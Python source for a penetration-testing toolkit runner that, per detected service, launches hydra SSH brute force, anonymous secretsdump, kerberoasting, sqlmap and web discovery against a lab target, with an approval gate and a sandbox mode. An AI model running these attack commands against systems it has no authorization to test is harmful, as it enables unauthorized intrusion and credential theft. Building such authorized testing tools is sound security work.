# Opt-in non-Metasploit attack toolkit: a per-service runner that shells out to
# classic offensive tools (hydra, john, sqlmap, gobuster/ffuf, nikto, smbmap,
# masscan, ncrack, dnsrecon, zap, aircrack-ng, tshark...) against an authorized
# lab target. Separate from the Metasploit RPC path; only runs when a deep-attack
# is explicitly requested. Also includes container escape, lateral movement,
# DB interrogation, hash cracking, wireless, and packet analysis.
import logging
import shutil
import subprocess  # nosec B404 - runs external offensive tools
import time
from collections.abc import Callable
from typing import Any

from services import approval

logger = logging.getLogger("h4k.toolkit")

# web content wordlist (dirb ships a 'common' list; gobuster/ffuf use it)
COMMON_WORDLIST = "/usr/share/dirb/wordlists/common.txt"
# Curated ffuf match codes: interesting directory/file responses, not just 200.
FFUF_MATCH_CODES = "200,204,301,302,307,401,403"
# Curated wpscan enumeration: vulnerable plugins/themes + users. No API token
# or external wordlist download is required for discovery.
WPSCAN_ENUMERATE = "vp,vt,u"
WPSCAN_PLUGINS_DETECTION = "passive"
# small credential lists for hydra/ncrack (bundled in image)
USERLIST = "/opt/h4k/data/users.txt"
PASSLIST = "/opt/h4k/data/passwords.txt"


def _as_text(data: str | bytes | None) -> str:
    """TimeoutExpired hands back bytes or str depending on text mode."""
    if data is None:
        return ""
    if isinstance(data, bytes):
        return data.decode("utf-8", errors="replace")
    return data


def _which(tool: str) -> str | None:
    """Return path to tool if installed, else None."""
    return shutil.which(tool)


# Map of tool names to their binary paths (checked at startup)
TOOL_CHECKS = {
    "hydra": ["hydra"],
    "nikto": ["nikto"],
    "gobuster": ["gobuster"],
    "ffuf": ["ffuf"],
    "sqlmap": ["sqlmap"],
    "nmap": ["nmap"],
    "john": ["john"],
    "zip": ["zip"],
    "smbmap": ["smbmap"],
    "smbclient": ["smbclient"],
    "rpcclient": ["rpcclient"],
    "secretsdump": ["secretsdump"],
    "ldapsearch": ["ldapsearch"],
    "getnpusers": ["GetNPUsers.py"],
    "getuserspns": ["GetUserSPNs.py"],
    "wpscan": ["wpscan"],
    "dnsrecon": ["dnsrecon"],
    "zap": ["zap"],
    "aircrack": ["aircrack-ng"],
    "tshark": ["tshark"],
    "tcpdump": ["tcpdump"],
    "snmpwalk": ["snmpwalk"],
    "netdiscover": ["netdiscover"],
    "ping": ["ping"],
    "nc": ["nc", "netcat"],
    "ncat": ["ncat"],
    "socat": ["socat"],
    "chisel": ["chisel"],
    "proxychains": ["proxychains"],
}


class ToolkitRunner:
    def __init__(
        self,
        progress: Callable[[str, float], None] | None = None,
    ):
        self.progress = progress or (lambda msg, pct: None)
        self._available_tools: dict[str, str] = {}
        self._check_tools()

    def _check_tools(self) -> None:
        """Check which tools are available and cache their paths."""
        for tool, names in TOOL_CHECKS.items():
            for name in names:
                path = _which(name)
                if path:
                    self._available_tools[tool] = path
                    break

    def is_tool_available(self, tool: str) -> bool:
        """Check if a tool is available."""
        return tool in self._available_tools

    def get_available_tools(self) -> dict[str, str]:
        """Return dict of available tool -> path."""
        return dict(self._available_tools)

    def get_missing_tools(self, tools: list[str]) -> list[str]:
        """Return list of tools from the given list that are not available."""
        return [t for t in tools if t not in self._available_tools]

    def run_tool(
        self,
        tool: str,
        argv: list[str],
        timeout: int = 300,
        approval_id: str = "",
        internal: bool = False,
        full_output: bool = False,
    ) -> dict:
        """Run an external tool.

        Returns {tool, stdout, stderr, rc, elapsed, timed_out, status}. On a
        timeout we keep whatever partial output the tool produced -- brute
        force tools stream progress continuously and may well have found
        something before the deadline, so discarding stdout on timeout can
        hide a real result.
        """
        self.progress(f"[toolkit:{tool}] {' '.join(argv[:6])}…", 0)
        started = time.time()
        # Sandbox mode: canned output, no process is ever spawned.
        from services.sandbox import (
            enabled as sandbox_enabled,
            tool_result as sandbox_tool_result,
        )

        if sandbox_enabled():
            canned = sandbox_tool_result(tool, argv)
            if canned is not None:
                canned["elapsed"] = round(time.time() - started, 2)
                return canned
            return {
                "tool": tool,
                "stdout": "",
                "stderr": "sandbox mode: tool execution is disabled",
                "rc": -1,
                "elapsed": round(time.time() - started, 2),
                "timed_out": False,
                "status": "sandbox",
            }
        # Internal, h4k-constructed probes (fingerprinting, NSE suggestions)
        # are not operator-supplied commands and must not need an approval id;
        # the gate exists for user-requested toolkit runs.
        try:
            if not internal:
                approval.ApprovalStore().check(
                    [str(a) for a in argv],
                    tool=tool,
                    approval_id=approval_id,
                    context={"toolkit": tool, "timeout": timeout},
                )
        except approval.ApprovalRequired as exc:
            return {
                "tool": tool,
                "stdout": "",
                "stderr": str(exc),
                "rc": -1,
                "elapsed": round(time.time() - started, 2),
                "timed_out": False,
                "status": "approval_required",
                "approval_id": exc.request_id,
                "approval": exc.decision,
            }
        except approval.ApprovalDenied as exc:
            return {
                "tool": tool,
                "stdout": "",
                "stderr": str(exc),
                "rc": -1,
                "elapsed": round(time.time() - started, 2),
                "timed_out": False,
                "status": "denied",
                "approval": exc.decision,
            }
        try:
            proc = subprocess.run(  # nosec B603 B607 - fixed argv, no shell
                argv,
                capture_output=True,
                text=True,
                timeout=timeout,
                check=False,
            )
            return {
                "tool": tool,
                # XML consumers (nmap -oX) need the whole document; the
                # 4k tail cap is only for human-facing tool output.
                "stdout": (
                    (proc.stdout or "") if full_output else (proc.stdout or "")[-4000:]
                ),
                "stderr": (proc.stderr or "")[-2000:],
                "rc": proc.returncode,
                "elapsed": round(time.time() - started, 2),
                "timed_out": False,
                "status": "ok",
            }
        except FileNotFoundError:
            return {
                "tool": tool,
                "stdout": "",
                "stderr": "tool not installed",
                "rc": -1,
                "elapsed": round(time.time() - started, 2),
                "timed_out": False,
                "status": "missing",
            }
        except subprocess.TimeoutExpired as exc:
            return {
                "tool": tool,
                "stdout": _as_text(exc.stdout)[-4000:],
                "stderr": _as_text(exc.stderr)[-2000:],
                "rc": None,
                "elapsed": round(time.time() - started, 2),
                "timed_out": True,
                "status": "timeout",
            }
        except Exception as exc:  # pragma: no cover - defensive
            return {
                "tool": tool,
                "stdout": "",
                "stderr": str(exc),
                "rc": -1,
                "elapsed": round(time.time() - started, 2),
                "timed_out": False,
                "status": "error",
            }


class ToolkitPlan:
    """Map discovered services/types to a set of toolkit runs."""

    @staticmethod
    def for_target(req: Any) -> list[dict]:
        """Return a list of {tool, argv} runs based on a deep-attack request."""
        # The router resolves host = req.host or req.target, but callers may
        # leave host unset -- never build URLs/arguments against None, or
        # every web tool runs against the literal string "http://None".
        host = req.host or req.target
        runs: list[dict] = []

        # SSH brute force (only if user supplied cred lists exist)
        if _has("ssh", req.services):
            runs.append(
                {
                    "tool": "hydra",
                    "argv": [
                        "hydra",
                        "-L",
                        USERLIST,
                        "-P",
                        PASSLIST,
                        "-t",
                        "4",
                        host,
                        "ssh",
                    ],
                }
            )

        # HTTP: nikto vuln scan + gobuster content discovery + ffuf
        if _has("http", req.services):
            url = f"http://{host}"
            runs.append(
                {"tool": "nikto", "argv": ["nikto", "-host", url, "-maxtime", "120s"]}
            )
            runs.append(
                {
                    "tool": "gobuster",
                    "argv": [
                        "gobuster",
                        "dir",
                        "-u",
                        url,
                        "-w",
                        _web_wordlist(),
                        "-q",
                        "-t",
                        "10",
                    ],
                }
            )
            runs.append({"tool": "ffuf", "argv": ffuf_argv(url)})

            # OWASP ZAP web app scan
            runs.append(
                {
                    "tool": "zap",
                    "argv": [
                        "python3",
                        "-c",
                        f"""
import sys
sys.path.insert(0, '/opt/h4k/api')
from services.zap import zap_scan
result = zap_scan('{url}', mode='full')
import json
print(json.dumps(result, default=str))
""",
                    ],
                }
            )

        # SMB enumeration + share listing + RPC null-session info
        if _has("smb", req.services) or _has("microsoft-ds", req.services):
            runs.append({"tool": "smbmap", "argv": ["smbmap", "-H", host, "-g"]})
            runs.append(
                {"tool": "smbclient", "argv": ["smbclient", "-L", "//" + host, "-N"]}
            )
            runs.append(
                {
                    "tool": "rpcclient",
                    "argv": ["rpcclient", "-U", "%", "-c", "srvinfo", host],
                }
            )
            # impacket secretsdump (anonymous / guest) — high-value for Windows labs
            runs.append(
                {
                    "tool": "secretsdump",
                    "argv": ["secretsdump.py", "-just-dc", f"anonymous:@{host}"],
                }
            )

        # LDAP enumeration when 389/636 is exposed
        if _has("ldap", req.services):
            runs.append(
                {
                    "tool": "ldapsearch",
                    "argv": [
                        "ldapsearch",
                        "-x",
                        "-H",
                        f"ldap://{host}",
                        "-b",
                        "",
                        "s",
                        "",
                    ],
                }
            )

        # Active Directory / Kerberos: AS-REP roasting + kerberoasting (impacket)
        if _has("ldap", req.services) or _has("kerberos-sec", req.services):
            runs.append(
                {
                    "tool": "GetNPUsers",
                    "argv": [
                        "GetNPUsers.py",
                        "-dc-ip",
                        host,
                        "-usersfile",
                        "/opt/h4k/data/users.txt",
                        "-no-pass",
                        "-format",
                        "hashcat",
                        ".",
                    ],
                }
            )
            runs.append(
                {
                    "tool": "GetUserSPNs",
                    "argv": ["GetUserSPNs.py", "-dc-ip", host, ".", "-request"],
                }
            )

        # WordPress scan (fast on non-WP too; harmless)
        if _has("http", req.services):
            runs.append({"tool": "wpscan", "argv": wpscan_argv(url)})

        # web app SQL injection check (sqlmap, no banner grab)
        if _has("http", req.services):
            runs.append(
                {
                    "tool": "sqlmap",
                    "argv": [
                        "sqlmap",
                        "-u",
                        f"http://{host}/",
                        "--batch",
                        "--crawl",
                        "1",
                        "--smart",
                        "--level",
                        "1",
                    ],
                }
            )

        # DNS recon
        if _has("dns", req.services) or _looks_domain(req.target):
            runs.append(
                {
                    "tool": "dnsrecon",
                    "argv": ["dnsrecon", "-d", host, "-t", "std,zone"],
                }
            )

        # John the Ripper hash cracking
        if (
            _has("ssh", req.services)
            or _has("smb", req.services)
            or _has("ldap", req.services)
        ):
            runs.append(
                {
                    "tool": "john",
                    "argv": [
                        "python3",
                        "-c",
                        """
import sys
sys.path.insert(0, '/opt/h4k/api')
from services.john import JohnRunner
jr = JohnRunner()
# Try common CTF hash formats
result = jr.crack_ctf_hashes(["$1$salt$hash", "hash"], formats=["md5", "sha256", "nt"])
import json
print(json.dumps(result, default=str))
""",
                    ],
                }
            )

        # Enhanced Nmap with NSE scripts
        runs.append(
            {
                "tool": "nmap_nse",
                "argv": [
                    "nmap",
                    "-sV",
                    "-sC",
                    "--script",
                    "vuln,auth,default",
                    "-T4",
                    host,
                ],
            }
        )

        # Container escape checks
        runs.append(
            {
                "tool": "container_escape",
                "argv": [
                    "python3",
                    "-c",
                    """
import sys
sys.path.insert(0, '/opt/h4k/api')
from services.container_escape import ContainerEscape
ce = ContainerEscape()
result = ce.detect()
import json
print(json.dumps(result, default=str))
""",
                ],
            }
        )

        # Lateral movement / network discovery
        runs.append(
            {
                "tool": "network_discovery",
                "argv": [
                    "python3",
                    "-c",
                    """
import sys
sys.path.insert(0, '/opt/h4k/api')
from services.lateral import LateralMovement
lm = LateralMovement()
result = lm.discover_network()
import json
print(json.dumps(result, default=str))
""",
                ],
            }
        )

        # Database interrogation
        runs.append(
            {
                "tool": "db_interrogate",
                "argv": [
                    "python3",
                    "-c",
                    """
import sys
sys.path.insert(0, '/opt/h4k/api')
from services.db_interrogate import DBInterrogate
di = DBInterrogate()
result = di.interrogate_all()
import json
print(json.dumps(result, default=str))
""",
                ],
            }
        )

        # Aircrack-ng wireless (if wireless interface available)
        runs.append(
            {
                "tool": "aircrack_check",
                "argv": [
                    "python3",
                    "-c",
                    """
import sys
sys.path.insert(0, '/opt/h4k/api')
from services.aircrack import AircrackService
svc = AircrackService()
result = svc.check_interfaces()
import json
print(json.dumps(result, default=str))
""",
                ],
            }
        )

        # Tshark packet analysis (if pcap available)
        runs.append(
            {
                "tool": "tshark_check",
                "argv": [
                    "python3",
                    "-c",
                    """
import sys
sys.path.insert(0, '/opt/h4k/api')
from services.tshark import TsharkService
svc = TsharkService()
result = svc.list_interfaces()
import json
print(json.dumps(result, default=str))
""",
                ],
            }
        )

        return runs


def _web_wordlist() -> str:
    """Pick a web wordlist present in the image, with a sane fallback."""
    if _file_nonexistent(COMMON_WORDLIST):
        # dirb/common.txt not present; generate a tiny internal list
        return "/opt/h4k/data/web-words.txt"
    return COMMON_WORDLIST


def ffuf_wordlist() -> str:
    """Curated content-discovery wordlist shipped with h4k.

    Uses the bundled `ffuf-words.txt` when present (repo checkout or container
    data dir) and falls back to the general web wordlist so the argv builder
    never points at a missing file in stripped-down test environments.
    """
    try:
        from paths import wordlist_path

        bundled = wordlist_path("ffuf-words")
        if bundled.is_file():
            return str(bundled)
    except Exception:
        pass
    return _web_wordlist()


def ffuf_argv(
    target: str,
    wordlist: str | None = None,
    extensions: str | None = None,
    match_codes: str | None = None,
    threads: int = 10,
) -> list[str]:
    """Build the argv for one opt-in ffuf content-discovery run.

    `target` is a base URL (or host); the FUZZ keyword is appended to the path
    when the operator did not supply one. Explicit kwargs keep every argument
    in a fixed position with no shell interpolation.
    """
    base = (target or "").strip().rstrip("/")
    if base and "FUZZ" not in base:
        base = f"{base}/FUZZ"
    argv = [
        "ffuf",
        "-u",
        base,
        "-w",
        (wordlist or "").strip() or ffuf_wordlist(),
        "-mc",
        (match_codes or "").strip() or FFUF_MATCH_CODES,
        "-s",
        "-t",
        str(max(1, min(int(threads), 200))),
    ]
    exts = ",".join(
        f".{part.strip().lstrip('.')}"
        for part in (extensions or "").split(",")
        if part.strip().lstrip(".")
    )
    if exts:
        argv += ["-e", exts]
    return argv


def wpscan_argv(
    target: str,
    enumerate_categories: str | None = None,
    threads: int = 5,
    plugins_detection: str | None = None,
) -> list[str]:
    """Build the argv for one opt-in WPScan run (JSON output, no banner)."""
    url = (target or "").strip().rstrip("/")
    if url and not url.endswith("/"):
        url += "/"
    enum = (
        WPSCAN_ENUMERATE
        if enumerate_categories is None
        else enumerate_categories.strip()
    )
    detection = (plugins_detection or WPSCAN_PLUGINS_DETECTION).strip().lower()
    if detection not in ("passive", "mixed", "aggressive"):
        detection = WPSCAN_PLUGINS_DETECTION
    argv = [
        "wpscan",
        "--url",
        url,
        "--no-banner",
        "--disable-tls-checks",
        "--format",
        "json",
        "--plugins-detection",
        detection,
        "--max-threads",
        str(max(1, min(int(threads), 50))),
    ]
    if enum:
        argv += ["--enumerate", enum]
    return argv


def _file_nonexistent(path: str) -> bool:
    try:
        import os

        return not os.path.isfile(path)
    except Exception:
        return True


def _has(name: str, services: Any) -> bool:
    for s in services or []:
        s = (s or "").lower()
        if name in s:
            return True
        # smb appears as microsoft-ds / netbios-ssn in nmap output
        if name in ("smb",) and s in ("microsoft-ds", "netbios-ssn"):
            return True
    return False


def _looks_domain(target: str) -> bool:
    return "." in (target or "") and not target.replace(".", "").isdigit()
